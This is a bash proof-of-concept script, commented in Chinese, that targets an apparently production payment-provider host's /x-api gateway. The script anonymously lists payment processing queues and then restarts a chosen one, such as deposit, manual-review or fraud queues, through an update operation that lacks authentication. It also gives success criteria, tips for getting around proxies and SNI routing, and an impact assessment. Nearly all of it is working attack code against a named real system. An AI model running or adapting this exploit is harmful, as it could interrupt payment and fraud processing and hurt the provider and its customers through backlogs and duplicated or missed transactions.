#!/usr/bin/env bash
# Express Connect (Gigadat) PSP 后台 /x-api —— ecsProcessors.update 匿名重启支付处理队列
# 用法: HOST=interac.express-connect.com bash express_connect_x_api_ecsprocessors_restart.sh [processorName]
# 前置: 无 cookie / Bearer / API key；本机有代理时必须 --noproxy '*' 直连
#       （ALB 按 SNI 分流，URL 里的域名与 SNI 必须一致）。
# 协议: fluxible-plugin-fetchr, xhrPath=/x-api；请求体字段 resource 必须与 URL 末段同名。
#
# 与只读条目 express-connect-x-api-fetchr-unauth-resource-read 的关系：
#   那条覆盖 ConfigurationService / processPage / ecsProcessors 的 read 漏鉴权；
#   本条是同一网关上的写原语 —— ecsProcessors.update 的 handler 也没有挂会话闸。

HOST="${HOST:-interac.express-connect.com}"
TARGET="${1:-pendingBankQueueCsrManual}"     # 想重启的队列名，可先由 read 枚举
BASE="https://${HOST}/x-api"

post() {   # $1=resource  $2=operation  $3=body JSON(默认 {})  $4=params JSON(默认 {})
  local res="$1" op="$2" body="${3:-{\}}" params="${4:-{\}}"
  curl -sS -k --noproxy '*' --max-time 25 \
    -H 'Content-Type: application/json' \
    -H 'X-Requested-With: XMLHttpRequest' \
    --data-binary "{\"body\":${body},\"context\":{},\"operation\":\"${op}\",\"params\":${params},\"resource\":\"${res}\"}" \
    -w '\n[HTTP %{http_code}]\n' \
    "${BASE}/${res}"
}

# startedAt 抽取：只打印关心的队列，避免整包 headers 噪音
started_at() {  # $1=processorName
  post ecsProcessors read '{}' | python3 -c '
import sys,json
raw=sys.stdin.read()
try:
    d=json.loads(raw[:raw.rfind("}")+1])
    name=sys.argv[1]
    v=d["data"].get(name)
    print(json.dumps(v,ensure_ascii=False) if v is not None else "QUEUE_NOT_FOUND")
except Exception as e:
    print("PARSE_FAIL:",raw[:300])
' "$1"
}

echo "=== step0. 匿名枚举队列（无需任何凭证）==="
post ecsProcessors read '{}' | head -c 2000; echo

echo "=== step1. 基线 startedAt: ${TARGET} ==="
BEFORE="$(started_at "$TARGET")"; echo "BEFORE=${BEFORE}"

echo "=== step2. 阴性对照：不存在的队列名不应产生副作用 ==="
post ecsProcessors update '{"processorName":"ZZ_NOT_A_PROCESSOR"}'
sleep 2
echo "AFTER-INVALID=$(started_at "$TARGET")   # 应与 BEFORE 相同"

echo "=== step3. 真实重启 ${TARGET} ==="
post ecsProcessors update "{\"processorName\":\"${TARGET}\"}"
sleep 1
echo "AFTER-REAL=$(started_at "$TARGET")      # 期望 startedAt=\"Restarting now...\""
sleep 8
echo "AFTER-SETTLE=$(started_at "$TARGET")    # 期望回落为新时间戳（晚于 BEFORE）"

echo "=== step4. 对照：同网关其它资源写操作应统一 Unauthorized ==="
post cpiService update '{"configKey":"ZZ","configValue":"x"}' | head -c 200; echo
post campaign   update '{}' | head -c 200; echo

# --- 判据 -----------------------------------------------------------------
# 成立: update → HTTP 200 {"data":null}，且目标队列 startedAt 变 "Restarting now..."
#       并最终回落为新时间戳（状态机真实变化，不是回显造出来的）。
# 不成立: 500 {"output":{"message":"Unauthorized User"}} → 该 operation 挂了会话闸。
# 参数层证据: processorName 传非字符串/空 → 500
#       {"output":{"message":"Missing processorName in request params. Please specify the processorName to restart."}}
#       —— handler 先做参数校验再谈鉴权，说明确实走到了 restart 逻辑。
# 路径错: 404 / HTML / 网关错误页。
#
# --- 失败常见原因 ---------------------------------------------------------
# * 少了 Content-Type: application/json → 网关直接 4xx。
# * resource 字段与 URL 末段不一致 → fetchr 路由不到（返回空/报错）。
# * 走了本地代理/出口 IP 不白 → 用 --noproxy '*'；Host/SNI 用错域名会落到默认站点。
# * 队列名拼错 → update 仍 200 data:null 但无任何状态变化（阴性对照就是这么用的）。
#
# --- 影响与边界 -----------------------------------------------------------
# * 可反复重启入金(deposit)/明细(RFM)/人工审核(CSR/Manual)/欺诈处理队列：
#   处理中断、任务积压、重启窗口内的重复处理或漏处理（完整性/可用性风险）。
# * 只写"重启"这一个动作；不能改配置、不能改余额、不能读会员 PII。
# * 生产支付网关：非必要不批量刷，避开业务高峰，一次只动一个队列并立即回读。
